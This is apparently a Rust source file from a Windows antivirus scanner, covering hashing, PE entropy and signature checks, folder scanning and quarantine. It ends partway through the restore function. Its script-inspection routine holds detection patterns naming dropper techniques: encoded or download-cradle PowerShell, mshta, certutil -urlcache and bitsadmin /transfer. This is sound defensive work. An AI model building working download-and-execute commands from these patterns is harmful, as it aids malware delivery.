//! Fast streaming file scanner: SHA-256 / MD5 (Windows CNG), PE header & entropy analysis,
//! Authenticode digital signature check, script/shortcut dropper inspection, exclusions, and Quarantine.

use std::{
    collections::HashSet,
    env,
    fs::{self, File},
    io::{Read, Seek, SeekFrom, Write},
    os::windows::fs::MetadataExt,
    path::{Path, PathBuf},
    ptr::null_mut,
    sync::atomic::{AtomicBool, Ordering},
    time::{SystemTime, UNIX_EPOCH},
};
use sha2::{Digest, Sha256};
use windows_sys::Win32::{
    Security::{Cryptography::*, WinTrust::*},
    Storage::FileSystem::{GetDriveTypeW, GetLogicalDrives},
};

use crate::db::{self, SignatureDb};

const MAX_READ_BYTES: u64 = 128 * 1024 * 1024;
const MAX_PE_SECTION_READ: usize = 8 * 1024 * 1024;
const ENTROPY_PACKED_THRESHOLD: f64 = 7.35;
const IMAGE_SCN_MEM_EXECUTE: u32 = 0x2000_0000;
const IMAGE_SCN_MEM_WRITE: u32 = 0x8000_0000;

/// Extensions prioritized during folder scans (executables, scripts, installers, shortcuts).
const SCANNABLE_EXTS: &[&str] = &[
    "exe", "dll", "sys", "scr", "cpl", "ocx", "drv",
    "msi", "msix", "bat", "cmd", "ps1", "vbs", "vbe",
    "js", "jse", "wsf", "hta", "lnk", "pif", "com",
];

#[derive(Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Debug)]
pub enum ThreatLevel {
    Critical = 3,
    High = 2,
    Medium = 1,
}

impl ThreatLevel {
    pub fn label(self) -> &'static str {
        match self {
            ThreatLevel::Critical => "CRITICAL",
            ThreatLevel::High => "HIGH",
            ThreatLevel::Medium => "MEDIUM",
        }
    }
}

#[derive(Clone, Copy, PartialEq, Eq, Debug)]
pub enum SigStatus {
    Signed,
    Unsigned,
    Invalid,
    Unknown,
}

impl SigStatus {
    pub fn label(self) -> &'static str {
        match self {
            SigStatus::Signed => "Signed",
            SigStatus::Unsigned => "Unsigned",
            SigStatus::Invalid => "Invalid Sig",
            SigStatus::Unknown => "Unknown",
        }
    }
}

#[derive(Clone, Debug)]
pub struct ThreatHit {
    pub level: ThreatLevel,
    pub threat_name: String,
    pub reason: String,
    pub path: PathBuf,
    pub pid: Option<u32>,
    pub sha256_hex: String,
    pub sig: SigStatus,
    pub can_quarantine: bool,
}

#[derive(Clone, Debug, Default)]
pub struct ScanProgress {
    pub scanned_files: u64,
    pub skipped_dirs: u64,
    pub current_path: String,
    pub hits: Vec<ThreatHit>,
}

const FILE_ATTRIBUTE_REPARSE_POINT: u32 = 0x0400;
const DRIVE_REMOVABLE: u32 = 2;
const DRIVE_FIXED: u32 = 3;

/// Lists accessible Fixed & Removable drive letters (e.g. `['C', 'E', 'F', 'G']`).
pub fn list_scan_drives() -> Vec<char> {
    let mut out = Vec::new();
    let mask = unsafe { GetLogicalDrives() };
    for i in 0..26u32 {
        if mask & (1 << i) == 0 {
            continue;
        }
        let ch = (b'A' + i as u8) as char;
        let root_w: [u16; 4] = [ch as u16, b':' as u16, b'\\' as u16, 0];
        let kind = unsafe { GetDriveTypeW(root_w.as_ptr()) };
        if (kind == DRIVE_FIXED || kind == DRIVE_REMOVABLE)
            && fs::read_dir(format!("{ch}:\\")).is_ok()
        {
            out.push(ch);
        }
    }
    out
}

/// High-risk & user-active roots for a fast drive-level Quick Scan (skips WinSxS/installer blobs).
pub fn drive_quick_roots(target: Option<char>, drives: &[char]) -> Vec<PathBuf> {
    let selected: Vec<char> = match target {
        Some(ch) => vec![ch],
        None => drives.to_vec(),
    };
    let mut out = Vec::new();
    for ch in selected {
        let base = PathBuf::from(format!("{ch}:\\"));
        let sub_candidates = [
            "Users",
            "ProgramData",
            "Temp",
            "tmp",
            "Downloads",
            "Download",
            "Games",
        ];
        let mut pushed_sub = false;
        for s in sub_candidates {
            let p = base.join(s);
            if p.is_dir() {
                out.push(p);
                pushed_sub = true;
            }
        }
        if let Ok(rd) = fs::read_dir(&base) {
            for ent in rd.flatten() {
                let p = ent.path();
                if p.is_file() && should_scan_extension(&p) {
                    out.push(p);
                } else if !pushed_sub && p.is_dir() {
                    let lower = normalize_path_cmp(&p);
                    if !is_skippable_system_dir(&lower) && !lower.ends_with("\\windows") {
                        out.push(p);
                    }
                }
            }
        }
    }
    out
}

/// Full recursive root list for a Deep Full Scan on one chosen drive or `ALL` drives.
pub fn drive_deep_roots(target: Option<char>, drives: &[char]) -> Vec<PathBuf> {
    match target {
        Some(ch) => vec![PathBuf::from(format!("{ch}:\\"))],
        None => drives.iter().map(|ch| PathBuf::from(format!("{ch}:\\"))).collect(),
    }
}

pub fn is_skippable_system_dir(lower_path: &str) -> bool {
    lower_path.ends_with("\\system volume information")
        || lower_path.ends_with("\\$winreagent")
        || lower_path.ends_with("\\recovery")
        || lower_path.ends_with("\\$recycle.bin")
        || lower_path.ends_with("\\programdata\\microsoft\\windows\\containers\\layers")
        || lower_path.contains("\\programdata\\microsoft\\windows\\containers\\layers\\")
}

pub fn should_skip_slow_wintrust(lower_path: &str) -> bool {
    lower_path.contains("\\windows\\winsxs\\")
        || lower_path.contains("\\windows\\servicing\\")
        || lower_path.contains("\\programdata\\microsoft\\windows\\containers\\")
}

#[derive(Clone, Debug)]
pub struct QuarantineItem {
    pub id: String,
    pub original_path: PathBuf,
    pub threat_name: String,
    pub reason: String,
    pub sha256_hex: String,
    pub timestamp: u64,
    pub size_bytes: u64,
}

pub fn quarantine_dir() -> PathBuf {
    let dir = db::data_dir().join("Quarantine");
    let _ = fs::create_dir_all(&dir);
    dir
}

pub fn exclusions_path() -> PathBuf {
    db::data_dir().join("exclusions.txt")
}

pub fn normalize_path_cmp(p: &Path) -> String {
    p.to_string_lossy().replace('/', "\\").trim_end_matches('\\').to_ascii_lowercase()
}

pub fn load_exclusions() -> Vec<PathBuf> {
    let Ok(txt) = fs::read_to_string(exclusions_path()) else {
        return Vec::new();
    };
    txt.lines()
        .map(str::trim)
        .filter(|l| !l.is_empty() && !l.starts_with('#'))
        .map(PathBuf::from)
        .collect()
}

pub fn save_exclusions(list: &[PathBuf]) -> Result<(), String> {
    let p = exclusions_path();
    if let Some(par) = p.parent() {
        fs::create_dir_all(par).map_err(|e| e.to_string())?;
    }
    let body: String = list.iter().map(|x| format!("{}\n", x.display())).collect();
    fs::write(p, body).map_err(|e| e.to_string())
}

pub fn add_exclusion(path: &Path) -> Vec<PathBuf> {
    let mut list = load_exclusions();
    let norm = normalize_path_cmp(path);
    if !list.iter().any(|x| normalize_path_cmp(x) == norm) {
        list.push(path.to_path_buf());
        let _ = save_exclusions(&list);
    }
    list
}

pub fn is_excluded(path: &Path, exclusions: &[PathBuf]) -> bool {
    let p_norm = normalize_path_cmp(path);
    if p_norm.contains(r"\yuukaaguard\quarantine") || p_norm.contains(r"\yuukaaguard\db") {
        return true;
    }
    exclusions.iter().any(|ex| {
        let e = normalize_path_cmp(ex);
        !e.is_empty() && (p_norm == e || p_norm.starts_with(&format!("{e}\\")))
    })
}

/// Discovers common PC game library directories across drives so gamers can whitelist them in 1 click.
pub fn discover_game_folders() -> Vec<PathBuf> {
    let candidates = [
        r"Program Files (x86)\Steam\steamapps\common",
        r"Program Files\Epic Games",
        r"SteamLibrary\steamapps\common",
        r"Games",
        r"Riot Games",
        r"GOG Games",
    ];
    let mut out = Vec::new();
    for letter in b'C'..=b'Z' {
        let root = format!("{}:\\", letter as char);
        if !Path::new(&root).exists() {
            continue;
        }
        for sub in candidates {
            let full = Path::new(&root).join(sub);
            if full.is_dir() {
                out.push(full);
            }
        }
    }
    out
}

pub fn quick_scan_roots() -> Vec<PathBuf> {
    let mut roots = Vec::new();
    if let Some(t) = env::var_os("TEMP").map(PathBuf::from) {
        roots.push(t);
    }
    if let Some(up) = env::var_os("USERPROFILE").map(PathBuf::from) {
        roots.push(up.join("Downloads"));
        roots.push(up.join("Desktop"));
    }
    if let Some(ap) = env::var_os("APPDATA").map(PathBuf::from) {
        roots.push(ap.join(r"Microsoft\Windows\Start Menu\Programs\Startup"));
    }
    if let Some(pd) = env::var_os("ProgramData").map(PathBuf::from) {
        roots.push(pd.join(r"Microsoft\Windows\Start Menu\Programs\Startup"));
    }
    roots.into_iter().filter(|p| p.is_dir()).collect()
}

pub fn should_scan_extension(path: &Path) -> bool {
    let ext = path.extension().and_then(|e| e.to_str()).unwrap_or("").to_ascii_lowercase();
    SCANNABLE_EXTS.contains(&ext.as_str())
}

// ---------- Cryptography (SHA-256 + Windows CNG MD5) ----------

pub fn md5_digest(bytes: &[u8]) -> Option<[u8; 16]> {
    let mut h = CngMd5::new()?;
    h.update(bytes);
    h.finish()
}

struct CngMd5 {
    alg: BCRYPT_ALG_HANDLE,
    hash: BCRYPT_HASH_HANDLE,
    obj: Vec<u8>,
}

impl CngMd5 {
    fn new() -> Option<Self> {
        unsafe {
            let mut alg: BCRYPT_ALG_HANDLE = null_mut();
            let id: Vec<u16> = "MD5\0".encode_utf16().collect();
            if BCryptOpenAlgorithmProvider(&mut alg, id.as_ptr(), std::ptr::null(), 0) < 0 {
                return None;
            }
            let mut obj_len = 0u32;
            let mut res = 0u32;
            let prop: Vec<u16> = "ObjectLength\0".encode_utf16().collect();
            let rc = BCryptGetProperty(alg, prop.as_ptr(), (&mut obj_len as *mut u32).cast(), 4, &mut res, 0);
            if rc < 0 || obj_len == 0 {
                BCryptCloseAlgorithmProvider(alg, 0);
                return None;
            }
            let mut obj = vec![0u8; obj_len as usize];
            let mut hash: BCRYPT_HASH_HANDLE = null_mut();
            if BCryptCreateHash(alg, &mut hash, obj.as_mut_ptr(), obj_len, std::ptr::null_mut(), 0, 0) < 0 {
                BCryptCloseAlgorithmProvider(alg, 0);
                return None;
            }
            Some(Self { alg, hash, obj })
        }
    }

    fn update(&mut self, data: &[u8]) {
        if data.is_empty() {
            return;
        }
        unsafe {
            let _ = BCryptHashData(self.hash, data.as_ptr(), data.len() as u32, 0);
        }
    }

    fn finish(self) -> Option<[u8; 16]> {
        let _ = self.obj.len();
        let mut out = [0u8; 16];
        let st = unsafe { BCryptFinishHash(self.hash, out.as_mut_ptr(), 16, 0) };
        (st >= 0).then_some(out)
    }
}

impl Drop for CngMd5 {
    fn drop(&mut self) {
        unsafe {
            if !self.hash.is_null() {
                let _ = BCryptDestroyHash(self.hash);
            }
            if !self.alg.is_null() {
                let _ = BCryptCloseAlgorithmProvider(self.alg, 0);
            }
        }
    }
}

pub fn hash_file_stream(path: &Path) -> Option<([u8; 32], Option<[u8; 16]>)> {
    let mut f = File::open(path).ok()?;
    let len = f.metadata().ok()?.len();
    if len > MAX_READ_BYTES {
        return None;
    }
    let mut sha = Sha256::new();
    let mut md5 = CngMd5::new();
    let mut buf = [0u8; 65536];
    loop {
        let n = f.read(&mut buf).ok()?;
        if n == 0 {
            break;
        }
        sha.update(&buf[..n]);
        if let Some(ref mut m) = md5 {
            m.update(&buf[..n]);
        }
    }
    let sha_arr: [u8; 32] = sha.finalize().into();
    let md5_arr = md5.and_then(|m| m.finish());
    Some((sha_arr, md5_arr))
}

pub fn to_hex(bytes: &[u8]) -> String {
    let mut s = String::with_capacity(bytes.len() * 2);
    for &b in bytes {
        use std::fmt::Write;
        let _ = write!(&mut s, "{b:02x}");
    }
    s
}

// ---------- Authenticode Digital Signature (Offline WinVerifyTrust) ----------

/// Maps a WinVerifyTrust HRESULT to SigStatus. Only bad digest, explicit distrust,
/// or revoked certificates are marked `Invalid`; offline root/chain gaps stay `Unknown`.
pub fn classify_wintrust_code(rc: u32) -> SigStatus {
    match rc {
        0 => SigStatus::Signed,
        0x800B_0100 => SigStatus::Unsigned, // TRUST_E_NOSIGNATURE
        0x8009_6010 // TRUST_E_BAD_DIGEST (file tampered after signing)
        | 0x800B_0111 // TRUST_E_EXPLICIT_DISTRUST
        | 0x800B_010C // CERT_E_REVOKED
        | 0x8009_6004 // TRUST_E_SUBJECT_FORM_UNKNOWN / corrupted signature
            => SigStatus::Invalid,
        _ => SigStatus::Unknown, // CERT_E_UNTRUSTEDROOT (0x800B0109), CERT_E_CHAINING (0x800B010A), etc.
    }
}

pub fn verify_signature(path: &Path) -> SigStatus {
    let wide: Vec<u16> = path.to_string_lossy().encode_utf16().chain(Some(0)).collect();
    unsafe {
        let mut file = WINTRUST_FILE_INFO {
            cbStruct: size_of::<WINTRUST_FILE_INFO>() as u32,
            pcwszFilePath: wide.as_ptr(),
            hFile: null_mut(),
            pgKnownSubject: null_mut(),
        };
        let mut data: WINTRUST_DATA = std::mem::zeroed();
        data.cbStruct = size_of::<WINTRUST_DATA>() as u32;
        data.dwUIChoice = WTD_UI_NONE;
        data.fdwRevocationChecks = WTD_REVOKE_NONE;
        data.dwUnionChoice = WTD_CHOICE_FILE;
        data.Anonymous.pFile = &mut file;
        data.dwStateAction = WTD_STATEACTION_VERIFY;
        data.dwProvFlags = WTD_CACHE_ONLY_URL_RETRIEVAL | WTD_REVOCATION_CHECK_NONE;
        let mut action = WINTRUST_ACTION_GENERIC_VERIFY_V2;
        let no_ui = -1isize as *mut core::ffi::c_void;
        let rc = WinVerifyTrust(no_ui, &mut action, (&mut data as *mut WINTRUST_DATA).cast());
        data.dwStateAction = WTD_STATEACTION_CLOSE;
        WinVerifyTrust(no_ui, &mut action, (&mut data as *mut WINTRUST_DATA).cast());
        classify_wintrust_code(rc as u32)
    }
}

// ---------- Pure-Rust PE Header, Section Hash (.mdb) & Entropy Inspector ----------

#[derive(Clone, Debug, Default)]
pub struct PeFindings {
    pub is_pe: bool,
    pub max_entropy: f64,
    pub has_rwx: bool,
    pub packer_name: Option<String>,
    pub mdb_hit: Option<String>,
}

pub fn shannon_entropy(data: &[u8]) -> f64 {
    if data.is_empty() {
        return 0.0;
    }
    let mut counts = [0u64; 256];
    for &b in data {
        counts[b as usize] += 1;
    }
    let len = data.len() as f64;
    let mut ent = 0.0f64;
    for &c in &counts {
        if c > 0 {
            let p = c as f64 / len;
            ent -= p * p.log2();
        }
    }
    ent
}

pub fn inspect_pe_file(path: &Path, db: &SignatureDb) -> PeFindings {
    let mut out = PeFindings::default();
    let Ok(mut f) = File::open(path) else {
        return out;
    };
    let mut dos = [0u8; 64];
    if f.read_exact(&mut dos).is_err() || &dos[0..2] != b"MZ" {
        return out;
    }
    let pe_off = u32::from_le_bytes(dos[60..64].try_into().unwrap()) as u64;
    if !(64..=4096).contains(&pe_off) || f.seek(SeekFrom::Start(pe_off)).is_err() {
        return out;
    }
    let mut hdr = [0u8; 24];
    if f.read_exact(&mut hdr).is_err() || &hdr[0..4] != b"PE\0\0" {
        return out;
    }
    out.is_pe = true;
    let num_sec = u16::from_le_bytes(hdr[6..8].try_into().unwrap()).min(64) as usize;
    let opt_sz = u16::from_le_bytes(hdr[20..22].try_into().unwrap()) as u64;

    let sec_table_off = pe_off + 24 + opt_sz;
    if f.seek(SeekFrom::Start(sec_table_off)).is_err() {
        return out;
    }
    let mut sec_buf = vec![0u8; num_sec * 40];
    if f.read_exact(&mut sec_buf).is_err() {
        return out;
    }

    for i in 0..num_sec {
        let s = &sec_buf[i * 40..(i + 1) * 40];
        let sec_name_raw = &s[0..8];
        let name_end = sec_name_raw.iter().position(|&b| b == 0).unwrap_or(8);
        let sec_name = String::from_utf8_lossy(&sec_name_raw[..name_end]).to_ascii_lowercase();
        let raw_size = u32::from_le_bytes(s[16..20].try_into().unwrap()) as usize;
        let raw_ptr = u32::from_le_bytes(s[20..24].try_into().unwrap()) as u64;
        let chars = u32::from_le_bytes(s[36..40].try_into().unwrap());

        if chars & (IMAGE_SCN_MEM_WRITE | IMAGE_SCN_MEM_EXECUTE) == (IMAGE_SCN_MEM_WRITE | IMAGE_SCN_MEM_EXECUTE) {
            out.has_rwx = true;
        }
        if sec_name.starts_with("upx") || sec_name.contains("themida") || sec_name.starts_with(".vmp") {
            out.packer_name = Some(sec_name.clone());
        }

        if (512..=MAX_PE_SECTION_READ).contains(&raw_size) && raw_ptr > 0 && f.seek(SeekFrom::Start(raw_ptr)).is_ok() {
            let mut data = vec![0u8; raw_size];
            if f.read_exact(&mut data).is_ok() {
                if let Some(m) = md5_digest(&data)
                    && let Some(hit) = db.lookup_pe_section(&m, raw_size as u64)
                {
                    out.mdb_hit = Some(hit);
                    return out;
                }
                if chars & IMAGE_SCN_MEM_EXECUTE != 0 || raw_size >= 4096 {
                    let e = shannon_entropy(&data);
                    if e > out.max_entropy {
                        out.max_entropy = e;
                    }
                }
            }
        }
    }
    out
}

// ---------- Script & LNK Dropper Inspection ----------

/// Checks that a CLI flag (e.g. `-enc`) is bounded cleanly and not part of a word like `decode-and-encode`.
pub fn has_flag_token(text: &str, flag: &str) -> bool {
    let bytes = text.as_bytes();
    let fbytes = flag.as_bytes();
    if fbytes.is_empty() || bytes.len() < fbytes.len() {
        return false;
    }
    let mut start = 0usize;
    while let Some(rel) = text[start..].find(flag) {
        let idx = start + rel;
        let end = idx + fbytes.len();
        let left_ok = idx == 0 || matches!(bytes[idx - 1], b' ' | b'\t' | b'\n' | b'\r' | b'"' | b'\'' | b'(' | b';' | b'&' | b'|');
        let right_ok = end == bytes.len() || matches!(bytes[end], b' ' | b'\t' | b'\n' | b'\r' | b'"' | b'\'' | b'=' | b':' | b';' | b')');
        if left_ok && right_ok {
            return true;
        }
        start = idx + 1;
    }
    false
}

pub fn is_js_package_library(ext: &str, lower_path: &str) -> bool {
    matches!(ext, "js" | "jse")
        && (lower_path.contains("\\node_modules\\")
            || lower_path.contains("\\npm-cache\\")
            || lower_path.contains("\\pnpm\\")
            || lower_path.contains("\\.vscode\\extensions\\"))
}

pub fn inspect_script_bytes(ext: &str, raw: &[u8]) -> Option<(&'static str, String)> {
    let is_script = matches!(ext, "bat" | "cmd" | "ps1" | "vbs" | "vbe" | "js" | "jse" | "wsf" | "hta" | "lnk");
    if !is_script {
        return None;
    }
    // Extract ASCII + UTF-16LE printable characters for `.lnk` and `.ps1` analysis.
    let mut text = String::with_capacity(raw.len().min(65536));
    for &b in &raw[..raw.len().min(128 * 1024)] {
        if (0x20..=0x7E).contains(&b) || b == b'\n' || b == b'\r' || b == b'\t' {
            text.push(b.to_ascii_lowercase() as char);
        }
    }
    if ext == "lnk" {
        let mut wide_ascii = String::new();
        for pair in raw[..raw.len().min(64 * 1024)].chunks_exact(2) {
            if pair[1] == 0 && (0x20..=0x7E).contains(&pair[0]) {
                wide_ascii.push(pair[0].to_ascii_lowercase() as char);
            }
        }
        text.push(' ');
        text.push_str(&wide_ascii);
    }

    // For JavaScript outside node_modules, require Windows Script Host indicators (`wscript.shell` / `activexobject`).
    if matches!(ext, "js" | "jse")
        && !text.contains("wscript.shell")
        && !text.contains("activexobject")
        && !text.contains("shell.application")
    {
        return None;
    }

    let has_ps_token = |s: &str| has_flag_token(s, "powershell") || has_flag_token(s, "powershell.exe") || has_flag_token(s, "pwsh");
    // Evaluate suspicious command combinations per line (or full extracted payload for `.lnk`).
    let chunks: Vec<&str> = if ext == "lnk" { vec![text.as_str()] } else { text.lines().collect() };
    for line in chunks {
        let has_ps = has_ps_token(line);
        let has_enc = has_flag_token(line, "-enc") || has_flag_token(line, "-encodedcommand") || line.contains("frombase64string");
        let has_iex = line.contains("invoke-expression") || line.contains("|iex") || line.contains("| iex") || line.contains("iex(");
        let has_dl = line.contains("http://") || line.contains("https://");
        let has_hidden = line.contains("-w hidden") || line.contains("-windowstyle hidden") || line.contains("wscript.shell");

        if has_ps && (has_enc || (has_iex && has_dl)) {
            return Some(("Heuristic.Script.ObfuscatedPS", "Obfuscated/download-cradle PowerShell command detected".into()));
        }
        if has_flag_token(line, "mshta") && (has_dl || line.contains("vbscript:") || line.contains("javascript:")) {
            return Some(("Heuristic.Dropper.MSHTA", "Remote script execution via mshta.exe".into()));
        }
        if has_flag_token(line, "certutil") && (has_flag_token(line, "-urlcache") || has_flag_token(line, "-decode")) {
            return Some(("Heuristic.Dropper.CertUtil", "Suspicious certutil download/decode command".into()));
        }
        if has_flag_token(line, "bitsadmin") && has_flag_token(line, "/transfer") && has_dl {
            return Some(("Heuristic.Dropper.BitsAdmin", "Background payload download via bitsadmin".into()));
        }
        if ext == "lnk" && has_ps && has_hidden {
            return Some(("Heuristic.Shortcut.HiddenExec", "Shortcut launches hidden PowerShell command".into()));
        }
    }
    None
}

// ---------- Combined File Scanner ----------

fn is_risky_location(lower_path: &str) -> Option<&'static str> {
    if lower_path.contains(r"\temp\") || lower_path.contains(r"\tmp\") {
        Some("temporary folder")
    } else if lower_path.contains(r"\$recycle.bin\") {
        Some("Recycle Bin")
    } else if lower_path.contains(r"\users\public\") {
        Some("Users\\Public")
    } else if lower_path.contains(r"\appdata\roaming\") {
        Some("AppData\\Roaming")
    } else {
        None
    }
}

pub fn scan_single_file(path: &Path, db: &SignatureDb, exclusions: &[PathBuf]) -> Option<ThreatHit> {
    scan_single_file_opts(path, db, exclusions, false)
}

pub fn should_suppress_osint_hit(threat_name: &str, sig: SigStatus) -> bool {
    sig == SigStatus::Signed && (threat_name.starts_with("TweetFeed.") || threat_name.contains(".Listed"))
}

pub fn scan_single_file_opts(path: &Path, db: &SignatureDb, exclusions: &[PathBuf], deep_mode: bool) -> Option<ThreatHit> {
    if !path.is_file() || is_excluded(path, exclusions) {
        return None;
    }
    if let Ok(me) = env::current_exe()
        && normalize_path_cmp(&me) == normalize_path_cmp(path)
    {
        return None;
    }

    let ext = path.extension().and_then(|e| e.to_str()).unwrap_or("").to_ascii_lowercase();
    let (sha256, md5) = hash_file_stream(path)?;
    let sha_hex = to_hex(&sha256);

    // 1. Exact SHA-256 / MD5 signature match (ignoring OSINT LOLBin false positives on valid signed official binaries)
    if let Some(name) = db.lookup_sha256(&sha256) {
        let sig = verify_signature(path);
        if !should_suppress_osint_hit(&name, sig) {
            return Some(ThreatHit {
                level: ThreatLevel::Critical,
                threat_name: name,
                reason: "Matched SHA-256 virus signature database".into(),
                path: path.to_path_buf(),
                pid: None,
                sha256_hex: sha_hex,
                sig,
                can_quarantine: true,
            });
        }
    }
    if let Some(m) = md5
        && let Some(name) = db.lookup_md5(&m)
    {
        let sig = verify_signature(path);
        if !should_suppress_osint_hit(&name, sig) {
            return Some(ThreatHit {
                level: ThreatLevel::Critical,
                threat_name: name,
                reason: "Matched MD5 virus signature database".into(),
                path: path.to_path_buf(),
                pid: None,
                sha256_hex: sha_hex,
                sig,
                can_quarantine: true,
            });
        }
    }

    // 2. Script & Shortcut dropper check (always skips heuristics on npm/node_modules JS libraries; hashes already ran above)
    let lower_path = normalize_path_cmp(path);
    if matches!(ext.as_str(), "bat" | "cmd" | "ps1" | "vbs" | "vbe" | "js" | "jse" | "wsf" | "hta" | "lnk")
        && !is_js_package_library(&ext, &lower_path)
        && let Ok(raw) = fs::read(path)
        && let Some((tname, reason)) = inspect_script_bytes(&ext, &raw)
    {
        return Some(ThreatHit {
            level: ThreatLevel::High,
            threat_name: tname.into(),
            reason,
            path: path.to_path_buf(),
            pid: None,
            sha256_hex: sha_hex,
            sig: SigStatus::Unsigned,
            can_quarantine: true,
        });
    }

    // 3. PE Section (.mdb) + Authenticode + Entropy / RWX heuristics
    if matches!(ext.as_str(), "exe" | "dll" | "sys" | "scr" | "cpl" | "ocx" | "drv") {
        let pe = inspect_pe_file(path, db);
        if let Some(hit_name) = pe.mdb_hit {
            return Some(ThreatHit {
                level: ThreatLevel::Critical,
                threat_name: hit_name,
                reason: "Matched PE section hash signature (.mdb)".into(),
                path: path.to_path_buf(),
                pid: None,
                sha256_hex: sha_hex,
                sig: SigStatus::Unknown,
                can_quarantine: true,
            });
        }
        if !pe.is_pe {
            return None;
        }
        let lower_path = normalize_path_cmp(path);
        if deep_mode && should_skip_slow_wintrust(&lower_path) {
            // In WinSxS/servicing during a Deep Full Scan, DB hashes + PE sections already ran; only flag RWX anomalies.
            if pe.has_rwx {
                return Some(ThreatHit {
                    level: ThreatLevel::High,
                    threat_name: "Heuristic.WinSxS.RWX".into(),
                    reason: "Executable inside servicing store has writable+executable RWX section".into(),
                    path: path.to_path_buf(),
                    pid: None,
                    sha256_hex: sha_hex,
                    sig: SigStatus::Unknown,
                    can_quarantine: false,
                });
            }
            return None;
        }
        let sig = verify_signature(path);
        if sig == SigStatus::Invalid {
            return Some(ThreatHit {
                level: ThreatLevel::Critical,
                threat_name: "Heuristic.InvalidSignature".into(),
                reason: "Tampered or broken Authenticode digital signature".into(),
                path: path.to_path_buf(),
                pid: None,
                sha256_hex: sha_hex,
                sig,
                can_quarantine: true,
            });
        }
        if sig == SigStatus::Signed {
            return None;
        }
        if let Some(loc) = is_risky_location(&lower_path) {
            if pe.has_rwx || pe.max_entropy >= ENTROPY_PACKED_THRESHOLD {
                return Some(ThreatHit {
                    level: ThreatLevel::High,
                    threat_name: format!("Heuristic.PackedPE ({:.2} entropy)", pe.max_entropy),
                    reason: format!(
                        "Unsigned binary in {loc} with {}{}",
                        if pe.has_rwx { "RWX section " } else { "" },
                        if pe.max_entropy >= ENTROPY_PACKED_THRESHOLD { "high packing entropy" } else { "" }
                    ),
                    path: path.to_path_buf(),
                    pid: None,
                    sha256_hex: sha_hex,
                    sig,
                    can_quarantine: true,
                });
            }
        } else if lower_path.contains(r"\downloads\") && pe.has_rwx && pe.max_entropy >= ENTROPY_PACKED_THRESHOLD {
            return Some(ThreatHit {
                level: ThreatLevel::Medium,
                threat_name: "Heuristic.Download.PackedRWX".into(),
                reason: format!("Unsigned Download binary with RWX section & {:.2} entropy", pe.max_entropy),
                path: path.to_path_buf(),
                pid: None,
                sha256_hex: sha_hex,
                sig,
                can_quarantine: true,
            });
        }
    }

    None
}

pub fn scan_folders<F>(
    roots: &[PathBuf],
    deep_mode: bool,
    db: &SignatureDb,
    exclusions: &[PathBuf],
    cancel: &AtomicBool,
    mut on_progress: F,
) -> ScanProgress
where
    F: FnMut(&ScanProgress),
{
    let mut prog = ScanProgress::default();
    let mut visited = HashSet::new();
    let mut stack: Vec<PathBuf> = Vec::new();

    for r in roots {
        if r.is_file() {
            prog.scanned_files += 1;
            prog.current_path = r.to_string_lossy().into_owned();
            if let Some(hit) = scan_single_file_opts(r, db, exclusions, deep_mode) {
                prog.hits.push(hit);
            }
        } else if r.is_dir() {
            stack.push(r.clone());
        }
    }

    while let Some(dir) = stack.pop() {
        if cancel.load(Ordering::Relaxed) {
            break;
        }
        let norm = normalize_path_cmp(&dir);
        if !visited.insert(norm.clone()) || is_excluded(&dir, exclusions) || is_skippable_system_dir(&norm) {
            continue;
        }
        let Ok(rd) = fs::read_dir(&dir) else {
            prog.skipped_dirs += 1;
            continue;
        };
        for ent in rd.flatten() {
            if cancel.load(Ordering::Relaxed) {
                break;
            }
            let p = ent.path();
            if let Ok(md) = fs::symlink_metadata(&p)
                && (md.file_type().is_symlink() || (md.file_attributes() & FILE_ATTRIBUTE_REPARSE_POINT != 0))
            {
                continue;
            }
            if p.is_dir() {
                stack.push(p);
            } else if should_scan_extension(&p) {
                prog.scanned_files += 1;
                prog.current_path = p.to_string_lossy().into_owned();
                if let Some(hit) = scan_single_file_opts(&p, db, exclusions, deep_mode) {
                    prog.hits.push(hit);
                }
                if prog.scanned_files % 16 == 0 {
                    on_progress(&prog);
                }
            }
        }
    }
    on_progress(&prog);
    prog
}

// ---------- Quarantine Vault (Reversible XOR Container) ----------

fn xor_transform(buf: &mut [u8], offset: usize) {
    for (i, b) in buf.iter_mut().enumerate() {
        *b ^= 0x5A ^ ((offset + i) as u8).wrapping_mul(31);
    }
}

pub fn quarantine_file(hit: &ThreatHit) -> Result<String, String> {
    if !hit.can_quarantine || !hit.path.is_file() {
        return Err("Target cannot be quarantined (not an isolated file on disk)".into());
    }
    let qdir = quarantine_dir();
    let ts = SystemTime::now().duration_since(UNIX_EPOCH).map_or(0, |d| d.as_secs());
    let short_hash = &hit.sha256_hex[..hit.sha256_hex.len().min(12)];
    let id = format!("{ts}_{short_hash}");
    let yq_path = qdir.join(format!("{id}.yq"));
    let meta_path = qdir.join(format!("{id}.qmeta"));

    let data = fs::read(&hit.path).map_err(|e| format!("Read failed (locked?): {e}"))?;
    let size = data.len() as u64;
    let mut masked = data;
    xor_transform(&mut masked, 0);
    fs::write(&yq_path, &masked).map_err(|e| e.to_string())?;

    let meta = format!(
        "{}|{}|{}|{}|{ts}|{size}",
        hit.path.display(),
        hit.threat_name.replace('|', "/"),
        hit.reason.replace('|', "/"),
        hit.sha256_hex
    );
    fs::write(&meta_path, meta).map_err(|e| e.to_string())?;

    if let Err(e) = fs::remove_file(&hit.path) {
        let _ = fs::remove_file(&yq_path);
        let _ = fs::remove_file(&meta_path);
        return Err(format!("Could not remove original file (run as Admin or kill running process first): {e}"));
    }
    Ok(id)
}

pub fn list_quarantine() -> Vec<QuarantineItem> {
    let qdir = quarantine_dir();
    let mut items = Vec::new();
    let Ok(rd) = fs::read_dir(&qdir) else {
        return items;
    };
    for ent in rd.flatten() {
        let p = ent.path();
        if p.extension().and_then(|e| e.to_str()) != Some("qmeta") {
            continue;
        }
        let Some(id) = p.file_stem().and_then(|s| s.to_str()).map(str::to_string) else {
            continue;
        };
        let Ok(txt) = fs::read_to_string(&p) else {
            continue;
        };
        let cols: Vec<&str> = txt.trim().split('|').collect();
        if cols.len() >= 6 {
            items.push(QuarantineItem {
                id,
                original_path: PathBuf::from(cols[0]),
                threat_name: cols[1].to_string(),
                reason: cols[2].to_string(),
                sha256_hex: cols[3].to_string(),
                timestamp: cols[4].parse().unwrap_or(0),
                size_bytes: cols[5].parse().unwrap_or(0),
            });
        }
    }
    items.sort_by(|a, b| b.timestamp.cmp(&a.timestamp));
    items
}

pub fn restore_quarantine(item: &QuarantineItem) -> Result<Vec<PathBuf>, String> {
    let qdir = quarantine_dir();
    let yq = qdir.join(format!("{}.yq", item.id));
